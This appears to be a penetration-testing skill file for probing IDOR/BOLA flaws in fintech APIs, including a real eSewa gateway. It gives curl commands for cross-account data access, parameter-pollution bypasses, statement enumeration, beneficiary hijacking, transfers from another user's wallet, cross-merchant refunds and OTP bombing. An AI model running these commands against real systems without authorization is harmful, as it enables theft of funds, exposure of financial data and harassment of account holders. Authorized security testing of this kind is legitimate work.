---
name: fintech-idor
description: "Test IDOR/BOLA vulnerabilities specific to fintech APIs — cross-user access to balances, transactions, profiles, and payment data using two authenticated accounts with systematic ID substitution."
---

## When to use

- Two test accounts with valid credentials are available.
- The API has user-specific endpoints that take user identifiers (esewa_id, user_id, account_number) in URL paths, query params, or request bodies.
- You need to prove whether Account A can access Account B's financial data.
- Authorization covers cross-account access testing.

## Inputs

| Input | Detail |
|---|---|
| Account A | Credentials and bearer token for first test user |
| Account B | Credentials and bearer token for second test user |
| User endpoints | Endpoints that return user-specific data (profile, balance, transactions, statements) |
| Recording proxy | All requests through `curl --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem --proxy http://127.0.0.1:8788` |

## Procedure

### Phase 1 — Authenticate both accounts

1. POST authenticate/v2 with Account A credentials → capture `access_token_A`.
2. POST authenticate/v2 with Account B credentials → capture `access_token_B`.
3. Record both esewa_ids, tokens, and device_unique_ids.

### Phase 2 — Map user-specific endpoints

Identify all endpoints containing user identifiers by:
1. Fetching the OpenAPI spec.
2. Looking for path parameters like `{esewa_id}`, `{user_id}`, `{account_id}`.
3. Looking for query parameters like `?esewa_id=`, `?user=`, `?account=`.
4. Endpoints typically include: profile, balance, transaction history, transaction detail, statement, KYC status, linked accounts.

### Phase 3 — Horizontal IDOR (A accessing B's data)

For each user-specific endpoint, execute this matrix:

| # | Test | Expected | IDOR if... |
|---|---|---|---|
| 1 | Token A + A's esewa_id in URL | 200 with A's data | Baseline |
| 2 | Token A + B's esewa_id in URL | 403 or A's data only | Returns B's data |
| 3 | Token B + B's esewa_id in URL | 200 with B's data | Baseline |
| 4 | Token B + A's esewa_id in URL | 403 or B's data only | Returns A's data |

Specific curl patterns:
```
# Baseline — Account A accessing own profile
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -H "Authorization: Bearer ${TOKEN_A}" \
  "https://rc-gateway.esewa.com.np/api-gw/esewa-user/api/gprs/user/profile"

# IDOR test — Account A accessing B's profile by swapping ID
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -H "Authorization: Bearer ${TOKEN_A}" \
  "https://rc-gateway.esewa.com.np/api-gw/esewa-user/api/gprs/${ESEWA_ID_B}/profile"
```

### Phase 4 — Transaction IDOR

1. With Token A, search Account B's transactions by passing B's esewa_id.
2. With Token A, attempt to view a specific transaction that belongs to Account B (if transaction IDs are sequential or guessable).
3. Check if transaction detail endpoints filter by the authenticated user or just the requested ID.

### Phase 5 — Balance IDOR

1. With Token A, request Account B's balance endpoint (swap esewa_id in path/query).
2. Compare response with Account B's actual balance (using Token B as control).
3. If balances match, confirmed IDOR.

### Phase 6 — Modify operations (if any exist)

1. With Token A, attempt to update Account B's profile fields.
2. With Token A, attempt to initiate actions on Account B (password reset, PIN change).
3. These are write-IDORs and are higher severity.

### Phase 7 — ID enumeration patterns

1. If esewa_ids are sequential phone numbers, try incrementing/decrementing by 1.
2. Check if internal IDs (CAS ID, user_id integers) are exposed and can be substituted.
3. Test UUID vs sequential ID endpoints — UUIDs are harder to guess but still vulnerable if the API doesn't validate ownership.

## Response comparison

For each IDOR test, compare the response from the cross-account request with:
- The baseline same-account request (should differ if access control works).
- The legitimate other-account request (should match if IDOR exists).

Key indicators of IDOR:
- Response contains the OTHER user's name, email, phone, balance, or transactions.
- Response status is 200 when it should be 403.
- Response data differs from the authenticated user's known data.

## Evidence requirements

- All requests through recording proxy at ≤5 req/s.
- For confirmed IDOR: show baseline (own data), cross-access (other's data), and control (other user's legitimate access) — three requests minimum.
- Redact actual sensitive data in findings but prove the fields differ between users.

## Advanced techniques

### Fintech-specific IDOR targets

```bash
# High-value fintech endpoints to systematically test
TARGETS=(
  "/api-gw/esewa-user/api/gprs/user/profile"
  "/api-gw/esewa-user/api/gprs/user/balance"
  "/api-gw/esewa-user/api/gprs/user/statement"
  "/api-gw/esewa-user/api/gprs/user/kyc"
  "/api-gw/esewa-user/api/gprs/user/linked-banks"
  "/api-gw/esewa-user/api/gprs/user/beneficiaries"
  "/api-gw/esewa-txn/api/gprs/transactions"
  "/api-gw/esewa-txn/api/gprs/transaction/{txn_id}"
  "/api-gw/esewa-txn/api/gprs/transaction/{txn_id}/receipt"
  "/api-gw/esewa-notification/api/gprs/notifications"
)
for EP in "${TARGETS[@]}"; do
  EP_RESOLVED="${EP//\{txn_id\}/$TARGET_TXN_ID}"
  STATUS=$(curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
    -o /dev/null -w "%{http_code}" \
    -H "Authorization: Bearer ${TOKEN_A}" \
    "https://TARGET${EP_RESOLVED}")
  echo "$EP → $STATUS"
done
```

### ID parameter pollution for IDOR bypass

```bash
# When standard ID swap returns 403, try parameter pollution
# Duplicate param — some frameworks take the last value
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -H "Authorization: Bearer ${TOKEN_A}" \
  "https://TARGET/api/user/profile?esewa_id=${ESEWA_ID_A}&esewa_id=${ESEWA_ID_B}"

# JSON body override when ID is also in URL
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -X POST -H "Authorization: Bearer ${TOKEN_A}" \
  -H "Content-Type: application/json" \
  -d "{\"esewa_id\":\"${ESEWA_ID_B}\"}" \
  "https://TARGET/api/user/${ESEWA_ID_A}/transactions"

# Array injection — request multiple IDs at once
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -X POST -H "Authorization: Bearer ${TOKEN_A}" \
  -H "Content-Type: application/json" \
  -d "{\"esewa_ids\":[\"${ESEWA_ID_A}\",\"${ESEWA_ID_B}\"]}" \
  "https://TARGET/api/users/bulk-profile"
```

### IDOR in PDF/statement generation

```bash
# Statement downloads often use predictable filenames or IDs
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -H "Authorization: Bearer ${TOKEN_A}" \
  "https://TARGET/api/statements/download?user_id=${ESEWA_ID_B}&month=2024-01"
# Check: does it return B's statement PDF?

# Try sequential statement IDs
for ID in $(seq 1000 1010); do
  curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
    -o /dev/null -w "Statement $ID → %{http_code} (%{size_download} bytes)\n" \
    -H "Authorization: Bearer ${TOKEN_A}" \
    "https://TARGET/api/statements/$ID"
done
```

### Write-IDOR escalation on fintech endpoints

```bash
# If read-IDOR confirmed, test write operations (highest severity)
# Change beneficiary on another user's account
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -X POST -H "Authorization: Bearer ${TOKEN_A}" \
  -H "Content-Type: application/json" \
  -d '{"beneficiary_name":"Attacker","account":"ATTACKER_ACCT"}' \
  "https://TARGET/api/users/${ESEWA_ID_B}/beneficiaries"

# Initiate transfer from another user's wallet
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -X POST -H "Authorization: Bearer ${TOKEN_A}" \
  -H "Content-Type: application/json" \
  -d '{"amount":1,"recipient":"${ESEWA_ID_A}"}' \
  "https://TARGET/api/users/${ESEWA_ID_B}/transfer"
```

### Cross-merchant IDOR in payment gateway APIs

```bash
# If the target acts as a payment gateway for merchants,
# test cross-merchant data access
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -H "Authorization: Bearer ${MERCHANT_A_TOKEN}" \
  "https://TARGET/api/merchant/${MERCHANT_B_ID}/transactions"

# Merchant settlement reports
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -H "Authorization: Bearer ${MERCHANT_A_TOKEN}" \
  "https://TARGET/api/settlements?merchant_id=${MERCHANT_B_ID}"

# Refund endpoints — can merchant A refund merchant B's transactions?
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -X POST -H "Authorization: Bearer ${MERCHANT_A_TOKEN}" \
  -H "Content-Type: application/json" \
  -d '{"transaction_id":"MERCHANT_B_TXN","reason":"test"}' \
  "https://TARGET/api/refund"
```

### IDOR in notification and OTP endpoints

```bash
# View another user's notification history
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -H "Authorization: Bearer ${TOKEN_A}" \
  "https://TARGET/api/users/${ESEWA_ID_B}/notifications"

# Trigger OTP to another user's phone (abuse for OTP bombing)
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -X POST -H "Authorization: Bearer ${TOKEN_A}" \
  -H "Content-Type: application/json" \
  -d "{\"esewa_id\":\"${ESEWA_ID_B}\",\"action\":\"resend_otp\"}" \
  "https://TARGET/api/otp/send"
```

### Severity assessment for fintech IDOR

| Data accessed | Impact | Severity |
|---|---|---|
| Balance of another user | Financial data exposure | Critical |
| Transaction history with amounts | Full financial profile leak | Critical |
| Initiate transfer from another wallet | Direct financial loss | Critical |
| KYC documents (ID card, photo) | Identity theft enablement | Critical |
| Profile (name, phone, email) | PII exposure | High |
| Statement/receipt download | Financial data + PII | High |
| Linked bank account details | Sensitive financial metadata | High |
| Notification history | Behavioral pattern leakage | Medium |
| Account existence confirmation | User enumeration | Low |

## What to report

- **Critical**: Can read another user's balance or initiate transactions on their behalf.
- **High**: Can read another user's transaction history or profile data.
- **Medium**: Can enumerate user existence or account states via IDOR.
- **Low**: Can access non-sensitive data of other users (e.g., public profile fields).
